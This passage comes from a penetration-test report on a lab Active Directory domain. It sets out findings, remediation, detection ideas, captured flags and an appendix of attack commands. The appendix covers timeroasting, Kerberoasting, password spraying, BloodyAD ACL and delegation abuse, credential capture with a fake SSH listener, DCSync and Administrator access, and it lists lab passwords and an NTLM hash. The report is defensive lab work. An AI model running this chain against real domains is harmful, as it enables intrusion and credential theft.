**Impact:** Movement from a WinRM-capable user to `IT-SUPPORT`, then control of `ryan.cole` (and peers) and access to the RDP desktop containing the SSH Remote Tool.

**Remediation:** Remove broad OU rights from `IT OU Operators`. Do not grant non-Tier-0 groups `OWNER`/`DACL` rights on OUs containing privileged users. Control object moves across tiers and monitor directory changes. Apply a tiered administration model so Tier-1 users cannot modify Tier-2/3 objects. Audit inherited ACLs, especially explicit Deny entries that may create a false sense of protection while leaving alternate operations available.

---

### F-07 — High — Targeted Kerberoasting of `ryan.cole`

**Affected:** `ryan.cole`, `IT-SUPPORT` (`oscar.mazerath`).

**Description:** Because `IT-SUPPORT` had `GenericWrite` over `ryan.cole`, the tester set `msDS-SupportedEncryptionTypes` to `4` (RC4) and added an SPN (`HTTP/planted-svc.hsm-defense.local`). A Kerberos service ticket was requested and cracked offline with Hashcat mode `13100`, yielding `napalmcrack`. RDP access as `ryan.cole` exposed the `HSM_Terminal.exe` application and the accompanying SSH-tool security notice.

**Evidence:** `ryan_kerberoast.log`, `ryanspn.txt`, `ryanspn.potfile`, `hashcat_ryan.log`, `ryan_password.txt`, `gettgt_ryan.txt`, `rdp_share/`.

**Impact:** RDP access to a workstation containing a credential-bearing internal tool; this access led directly to capture of `ITOPS01$` and the Domain Administrator chain.

**Remediation:** Remove `GenericWrite` from `IT-SUPPORT` over peer accounts. Prevent non-administrators from modifying SPNs or `msDS-SupportedEncryptionTypes`. Enable Kerberos AES and alert on RC4 (`etype 0x17`) TGS requests for accounts that should not use RC4. Enforce strong, unique passwords and protect RDP with MFA and privileged access workstations. Do not store credential-bearing tools on standard user desktops.

---

### F-08 — High — Weak domain password policy and password reuse

**Affected:** `hsm-defense.local` domain; multiple user and machine accounts.

**Description:** The domain password policy reported `Password Complexity Flags: 000000`, minimum length 8, and no maximum password age. Multiple accounts used weak or reused passwords: `Password123` (`HELPDESK01$`, and resets performed during testing), `//newpassword123` (`caleb.turner`, `aaron.pierce`), `napalmcrack` (`ryan.cole`), and `paSSword2459` (`ITOPS01$`).

**Evidence:** `nxc_smb_kelly_krb.txt` (password policy), `timeroast.potfile`, `spray_default_password.txt`, `ryan_password.txt`, `credentials_captured.txt`.

**Impact:** Systemic enabler of timeroasting, Kerberoasting, and password-spray success. Almost every credential-based step in the chain depended on a weak or reused password.

**Remediation:** Enforce a modern password policy with a minimum length of at least 14 characters for privileged accounts, allow long passphrases, and block common/breached passwords. Ban password reuse with a password filter or credential-health tooling. Deploy LAPS for local administrator passwords. Require MFA for RDP, WinRM, VPN, and administrative access. Rotate all lab credentials before any production reuse.

---

### F-09 — Medium — Support portal exposes security-sensitive ticket details

**Affected:** `support.hsm-defense.local`.

**Description:** Any member of `IT-TICKET-HANDLERS` who authenticated to the support portal could read tickets disclosing the static `HELPDESK01$` password configuration, `jason.caldwell`'s `logonHours` issue and `luke.harrison`'s involvement, `caleb.turner`'s OU permission problem and the suspected Deny ACE behavior, and the SSH Remote Tool's encryption weakness. The static JavaScript console also disclosed the MariaDB version, host, and port via `db-info`.

**Evidence:** `support_tickets.txt`, `support_dashboard_kelly.html`.

**Impact:** The portal acted as an attack roadmap, reducing reconnaissance time and pointing directly at the accounts and tools that enabled escalation. It also disclosed infrastructure details useful for later stages.

**Remediation:** Apply need-to-know access to tickets and redact credential, configuration, and security details from general help-desk views. Separate security-sensitive tickets into restricted queues. Do not expose database version or host information in client-side JavaScript. Review portal authentication (prefer SSO/MFA over Basic auth).

---

## 7. Detection Opportunities

These are defensive recommendations rather than evidence collected from target logs; no Windows event-log collection was performed during the lab.

- **Timeroasting:** alert on MS-SNTP queries from non-DC hosts or bursts of RID-based requests; restrict UDP 123 to Domain Controllers.
- **Directory ACL and attribute changes:** monitor Event `5136` for modifications to `nTSecurityDescriptor`, `userAccountControl`, `msDS-AllowedToDelegateTo`, `servicePrincipalName`, `msDS-SupportedEncryptionTypes`, `logonHours`, and `distinguishedName`.
- **Account takeover actions:** monitor Event `4724` (password reset), `4728`/`4732` (group membership changes), and `4742` (computer account changes).
- **Kerberos abuse:** alert on Event `4769` for RC4 TGS requests (etype `0x17`) and for service tickets targeting `ldap/DC` or other high-value SPNs by unexpected accounts; correlate with SPN or `msDS-SupportedEncryptionTypes` changes.
- **DCSync:** monitor Event `4662` for replication rights GUIDs accessed by non-Domain Controller accounts; correlate with S4U ticket issuance and unusual LDAP access.
- **Credential access:** alert on access to `my.ini`, `mysql.exe` execution from unusual parents, WinRM/RDP logons to a Domain Controller from user workstations, and outbound SSH connections to non-approved hosts.
- **Portal abuse:** log Basic-auth access to `support.hsm-defense.local` and alert on help-desk accounts retrieving security-related tickets outside normal workflow.

---

## 8. Conclusion

The HSM Defense lab was fully compromised from a single assumed-breach domain user. The escalation was not the result of a single bug; it was a chain of trust and configuration failures:

1. A static machine-account password and weak credentials exposed via timeroasting.
2. Excessive ACLs that allowed ownership takeover, group membership abuse, password resets, attribute writes, and object moves.
3. Credentials stored in plaintext and protected only by easily cracked MD5 hashes and password reuse.
4. An internal application that sent a privileged machine credential to an arbitrary host without verifying its identity.
5. A service-account ACL chain that permitted modification of constrained-delegation settings and, ultimately, Domain Administrator impersonation and DCSync.

Both required flags were obtained directly from the target:

- **User flag:** `FLAG{HSM_OPSEC_KEEP_IT_INTERNAL}` — `C:\Users\caleb.turner\Desktop\user.txt` (WinRM as `hsmdefense\caleb.turner`)
- **Root flag:** `FLAG[HSM_DELEGATION_OVERRIDE]` — `C:\Users\Administrator\Desktop\root.txt` (WinRM as `hsmdefense\administrator`)

---

## Appendix A — Key Commands and Tooling

Commands below are shown in a canonical form. Exact ccache names, target syntax, and full output are preserved in the referenced evidence files and scripts.

### A.1 Environment setup

```bash
# krb5.conf realm: HSM-DEFENSE.LOCAL, KDC: 10.1.152.151
export KRB5_CONFIG="$PWD/krb5.conf"
export KRB5CCNAME="$PWD/tickets/<account>.ccache"

# Hostname resolution without root: private user-namespace bind mount
./hsm-run.sh <command> [args...]
```

### A.2 Enumeration

```bash
nmap -Pn -sT -p 25,53,80,88,110,135,139,143,389,445,464,587,593,636,3268,3269,3306,3389,5985,5986,9389,47001 \
  --reason -oN nmap_targeted_ports.txt 10.1.152.151

nmap -Pn -sT -sV -p 25,53,80,110,135,139,143,445,3389 \
  --script=banner,http-title,smb-os-discovery,rdp-ntlm-info \
  -oN nmap_services.txt 10.1.152.151
```

### A.3 Kerberos authentication and AD enumeration

```bash
getTGT.py hsm-defense.local/kelly.johnson:'Lordofwar' -dc-ip 10.1.152.151
nxc smb dc.hsm-defense.local -k --use-kcache --shares
# BloodHound collection with Kerberos; analysis in bh_analyze.py and bh_*.txt
```

### A.4 Timeroasting

```bash
python3 timeroast.py 10.1.152.151 -o timeroast.hashes
hashcat -m 31300 timeroast.hashes /usr/share/wordlists/rockyou.txt
getTGT.py hsm-defense.local/'HELPDESK01$':Password123 -dc-ip 10.1.152.151
```

### A.5 BloodyAD operations (CANONICAL)

All BloodyAD operations targeted `--host dc.hsm-defense.local -d hsm-defense.local`, using the active identity described in the left column.

| Identity | Operation | Evidence |
|---|---|---|
| `HELPDESK01$` | Set owner of `SERVICEDESK` to `HELPDESK01$`; grant `HELPDESK01$` `GenericAll` on `SERVICEDESK`; add `HELPDESK01$` to `SERVICEDESK` | `helpdesk01_abuse.log` |
| `HELPDESK01$` / `SERVICEDESK` | Set `luke.harrison` and `jason.caldwell` passwords to `Password123` through inherited `ForceChangePassword` rights | `helpdesk01_abuse.log` |
| `luke.harrison` | Set `jason.caldwell` `logonHours` using `--raw --b64 -v '////////////////////////////'` (21 bytes of `0xFF`) | `luke_writable.txt` |
| `jason.caldwell` | Read MariaDB `my.ini`; query `new_employees.employees` on `127.0.0.1:3306` with `mysql.exe` | `mariadb_enum.txt` |
| `caleb.turner` | Change `oscar.mazerath` `distinguishedName` to `CN=OSCAR.MAZERATH,OU=IT-Tier3,DC=hsm-defense,DC=local`; reset password to `Password123` | `caleb_oscar_move.log` |
| `oscar.mazerath` / `IT-SUPPORT` | Set `ryan.cole` `msDS-SupportedEncryptionTypes` to `4`; add SPN `HTTP/planted-svc.hsm-defense.local` | `ryan_kerberoast.log` |
| `ITOPS01$` | Grant `ITOPS01$` `GenericAll` on `SVC_DELEGATE`; reset `SVC_DELEGATE` password to `Password123` | `itops01_abuse.log`, `itops01_writable.txt` |
| `svc_delegate` | Add `TRUSTED_TO_AUTH_FOR_DELEGATION` to `HELPDESK01$`; set `msDS-AllowedToDelegateTo` to `ldap/DC.hsm-defense.local` | `delegation_setup.log` |

Representative command forms:

```bash
bloodyAD --host dc.hsm-defense.local -d hsm-defense.local ... \
  set object jason.caldwell logonHours --raw --b64 -v '////////////////////////////'

bloodyAD --host dc.hsm-defense.local -d hsm-defense.local ... \
  set object oscar.mazerath distinguishedName \
  -v 'CN=OSCAR.MAZERATH,OU=IT-Tier3,DC=hsm-defense,DC=local'
```

### A.6 Password cracking and spray

```bash
# MariaDB MD5 hash (mode 0)
hashcat -m 0 employee_hashes.txt /usr/share/wordlists/rockyou.txt

# Kerberos SMB spray in Kerberos mode (NTLM disabled)
nxc smb dc.hsm-defense.local -k --use-kcache -u users.txt -p '//newpassword123'

# Targeted Kerberoast and crack
GetUserSPNs.py -k -no-pass -dc-ip 10.1.152.151 -request-user RYAN.COLE ...
hashcat -m 13100 ryanspn.txt /usr/share/wordlists/rockyou.txt
```

### A.7 RDP and credential capture

```bash
# FreeRDP with Kerberos ccache and redirected evidence directory
xfreerdp3 /v:dc.hsm-defense.local /u:ryan.cole /d:hsm-defense.local \
  /sec:nla /p:napalmcrack \
  "/kerberos:cache:$PWD/tickets/ryan.cole.ccache" \
  /cert:ignore /size:1440x900 +clipboard \
  "/drive:share,$PWD/rdp_share"

# Fake SSH listener used to receive the credential from HSM_Terminal.exe
python3 ssh_capture.py
```

### A.8 Delegation, DCSync, and final access

```bash
getST.py -k -no-pass -dc-ip 10.1.152.151 \
  -spn ldap/DC.hsm-defense.local -impersonate Administrator ...

secretsdump.py -k -no-pass -dc-ip 10.1.152.151 -just-dc-user Administrator ...

getTGT.py hsm-defense.local/Administrator \
  -hashes :639428eb318f47dae9703363da3fb30f -dc-ip 10.1.152.151

# Evil-WinRM with the resulting Kerberos ccache
evil-winrm -i dc.hsm-defense.local -r hsm-defense.local -u Administrator
```

---

## Appendix B — Evidence Artifacts

All paths are relative to `~/hacksmarter/hsm_defense/`.

| Area | Files |
|---|---|
| Network enumeration | `nmap_targeted_ports.txt`, `nmap_services.txt`, `nmap_allports.txt` |
| Web / portal | `support_headers.txt`, `support_tickets.txt`, `support_dashboard_kelly.html`, `support_tickets_javascript.txt` |
| BloodHound / AD | `bloodhound/`, `bh_analyze.py`, `bh_groups.txt`, `bh_users_summary.txt`, `bh_aces_kelly.txt` |
| Kerberos helpers | `krb5.conf`, `hosts`, `hsm-run.sh`, `tickets/` |
| Timeroasting | `timeroast.py`, `timeroast.hashes`, `timeroast.potfile` |
| Initial access | `creds.txt`, `gettgt_kelly.txt`, `nxc_smb_kelly_krb.txt` |
| `HELPDESK01$` / `SERVICEDESK` | `gettgt_helpdesk01.txt`, `helpdesk01_abuse.log`, `luke_writable.txt` |
| `jason.caldwell` | `jason_enum.txt`, `evilwinrm_jason_test.txt` |
| MariaDB / spray | `mariadb_enum.txt`, `employee_hashes.txt`, `employee_md5.potfile`, `spray_default_password.txt` |
| `caleb.turner` / user flag | `gettgt_caleb.txt`, `caleb_session.txt`, `caleb_writable.txt`, `user_flag.txt` |
| OU move / `oscar.mazerath` | `caleb_oscar_move.log`, `oscar_writable.txt` |
| Targeted Kerberoast / RDP | `ryan_kerberoast.log`, `ryanspn.txt`, `ryanspn.potfile`, `hashcat_ryan.log`, `ryan_password.txt`, `gettgt_ryan.txt`, `rdp_ryan.log` |
| Remote tool / capture | `rdp_share/HSM_Terminal.exe`, `rdp_share/HSM-Defense IT_Notice_SSH-Remote-Tool_Usage.eml`, `ssh_capture.py`, `ssh_capture.log`, `ssh_capture_stdout.log`, `credentials_captured.txt` |
| `ITOPS01$` / `SVC_DELEGATE` | `gettgt_itops01.txt`, `itops01_writable.txt`, `itops01_abuse.log` |
| Delegation | `helpdesk01_before_delegation.txt`, `delegation_setup.log` |
| Impersonation / DCSync | `getst_admin.log`, `dcsync_admin.log`, `gettgt_admin.txt` |
| Root flag | `admin_root.txt`, `root_flag.txt` |
| Cleanup | `image_cleanup.txt` |

---

## Appendix C — Changes Made to the Target

These changes were made to demonstrate the full attack path in the lab. They were not reverted. In a production engagement they would be documented in a change log and rolled back or rotated.

| Object | Change |
|---|---|
| `SERVICEDESK` | Owner changed to `HELPDESK01$`; `HELPDESK01$` granted `GenericAll`; `HELPDESK01$` added to the group. |
| `luke.harrison` | Password reset to `Password123`. |
| `jason.caldwell` | `logonHours` set to 21 bytes of `0xFF` (all hours); password reset to `Password123`. |
| `oscar.mazerath` | Moved from `OU=IT-Tier1` to `OU=IT-Tier3`; password reset to `Password123`. |
| `ryan.cole` | `msDS-SupportedEncryptionTypes` set to `4`; SPN `HTTP/planted-svc.hsm-defense.local` added. |
| `SVC_DELEGATE` | `ITOPS01$` granted `GenericAll`; password reset to `Password123`. |
| `HELPDESK01$` | `TRUSTED_TO_AUTH_FOR_DELEGATION` added to `userAccountControl`; `msDS-AllowedToDelegateTo` set to `ldap/DC.hsm-defense.local`. |
| `caleb.turner` / `aaron.pierce` | No password changes; successful Kerberos logons with `//newpassword123`. |

---

## Appendix D — Cleanup, Limitations, and Notes

### Cleanup performed

- All 13 screenshot files were deleted at the end of the engagement. A final recursive check of the working directory returned zero `.png` and zero `.jpg` files; the folder now contains text evidence, scripts, extracted tool artifacts, and this report.
- Task-owned processes were stopped: the FreeRDP client, the `Xvfb :99` display, the `xfwm4` window manager on display `:99`, and the fake SSH server. Port `2222/tcp` was confirmed no longer listening.
- Task-created temporary files in `/tmp` and a stray `/home/matt/ssh_capture.pid` were removed.
- Python packages upgraded or installed for tooling (`pyOpenSSL`, `pyinstxtractor-ng`, `xdis`, `pycryptodome`) were left installed in the user site-packages directory; they were not reverted.

### Limitations

- `HSM_Terminal.exe` embedded `ssh_remote2.pyc` protected by PyArmor; source recovery was not completed. The credential leak was nevertheless demonstrated dynamically through the fake SSH listener, which is sufficient proof of the vulnerability.
- Evidence is text-only because screenshots were removed as requested.
- The engagement covered one Domain Controller. No other hosts or network segments were in scope.
- The starting point was an assumed breach: no initial access vector for `kelly.johnson` was investigated.
- The final DCSync was performed after obtaining an S4U service ticket for `ldap/DC.hsm-defense.local`. The observed output confirmed the Administrator NTLM hash and subsequent Domain Administrator WinRM session; the exact internal ticket-selection behavior of the Impacket tools was not analyzed further.
